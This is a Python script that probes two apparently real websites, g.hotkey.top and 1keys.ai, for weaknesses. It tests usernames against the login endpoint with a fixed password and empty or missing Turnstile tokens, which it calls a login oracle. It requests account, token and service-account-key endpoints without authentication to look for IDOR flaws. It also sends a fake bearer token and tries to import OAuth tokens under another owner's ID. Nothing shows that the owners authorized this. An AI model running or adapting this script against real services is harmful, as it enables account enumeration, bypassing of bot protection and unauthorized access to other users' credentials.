#!/usr/bin/env python3
# k590 probe: g.hotkey.top login-turnstile oracle + IDOR surface existence/param probes
import json, time, urllib.request, urllib.error, sys

BASE = "https://g.hotkey.top"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def raw(method, path, body=None, headers=None, base=BASE, timeout=20):
    h = {"User-Agent": UA, "Accept": "application/json, text/plain, */*", "Origin": base, "Referer": base + "/"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = json.dumps(body).encode() if not isinstance(body, (bytes, str)) else (body.encode() if isinstance(body, str) else body)
        h["Content-Type"] = "application/json"
    req = urllib.request.Request(base + path, data=data, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        try: b = e.read().decode("utf-8", "replace")
        except Exception: b = ""
        return e.code, b, time.time() - t0
    except Exception as ex:
        return -1, repr(ex), time.time() - t0

def show(tag, m, p, st, bb, dt):
    print(f"[{tag}] {m} {p} -> {st} ({dt:.1f}s) {bb[:400].replace(chr(10),' ')}", flush=True)

def main():
    print("K590 START", time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()), flush=True)
    st, bb, dt = raw("GET", "/api/turnstile-config"); show("0", "GET", "/api/turnstile-config", st, bb, dt); time.sleep(0.6)
    st, bb, dt = raw("GET", "/api/session"); show("0", "GET", "/api/session", st, bb, dt); time.sleep(0.6)

    wpw = "Qq9!zK2mTt7#Vb"
    for i, u in enumerate(["admin", "zzz_nouser_9x", "supplier", "hotkey", "owner", "admin1", "vendor"]):
        st, bb, dt = raw("POST", "/api/login", {"username": u, "password": wpw, "turnstile_token": ""})
        show(f"L{i}", "POST", f"/api/login u={u}", st, bb, dt); time.sleep(0.8)

    st, bb, dt = raw("POST", "/api/login", {}); show("L8", "POST", "/api/login {}", st, bb, dt); time.sleep(0.8)
    st, bb, dt = raw("POST", "/api/login", {"username": "admin", "password": wpw}); show("L9", "POST", "/api/login notoken", st, bb, dt); time.sleep(0.8)

    paths = ["/api/accounts", "/api/imports", "/api/imports/1", "/api/accounts/1", "/api/accounts/1001",
             "/api/accounts?owner=1&page=1&page_size=1", "/api/accounts?owner=0", "/api/accounts?member=1",
             "/api/reports/member-usage/1/keys", "/api/accounts/import-tokens", "/api/accounts/owner-options",
             "/api/api-tokens", "/api/service-account-key", "/api/dashboard", "/api/usage/summary"]
    for i, p in enumerate(paths):
        st, bb, dt = raw("GET", p); show(f"E{i}", "GET", p, st, bb, dt); time.sleep(0.6)

    vh = {"Authorization": "Bearer vks_deadbeefdeadbeefdeadbeefdeadbeef"}
    for i, p in enumerate(["/api/me", "/api/accounts", "/api/imports", "/api/api-tokens"]):
        st, bb, dt = raw("GET", p, headers=vh); show(f"V{i}", "GET", p + " [vks bogus]", st, bb, dt); time.sleep(0.6)

    st, bb, dt = raw("POST", "/api/accounts/import-tokens",
                     {"text": "{\"refresh_token\":\"1//zz\",\"client_id\":\"x.apps.googleusercontent.com\",\"client_secret\":\"x\",\"owner_id\":1}",
                      "on_existing": "skip", "owner_id": 1}, headers=vh)
    show("W0", "POST", "/api/accounts/import-tokens [vks bogus owner_id=1]", st, bb, dt); time.sleep(0.6)
    st, bb, dt = raw("POST", "/api/accounts/import-tokens", {"text": "x", "owner_id": 1})
    show("W1", "POST", "/api/accounts/import-tokens [anon owner_id=1]", st, bb, dt); time.sleep(0.6)

    B1 = "https://1keys.ai"
    for i, p in enumerate(["/api/user/vendors/as/credentials", "/api/user/vendors/as/credentials?user_id=1",
                           "/api/supplier/accounts", "/api/supplier/vendor-credentials?user_id=1",
                           "/api/supplier/subusers", "/api/accounts", "/api/imports"]):
        st, bb, dt = raw("GET", p, base=B1); show(f"K{i}", "GET", p + " @1keys", st, bb, dt); time.sleep(0.5)

    print("K590 DONE", time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()), flush=True)

if __name__ == "__main__":
    main()
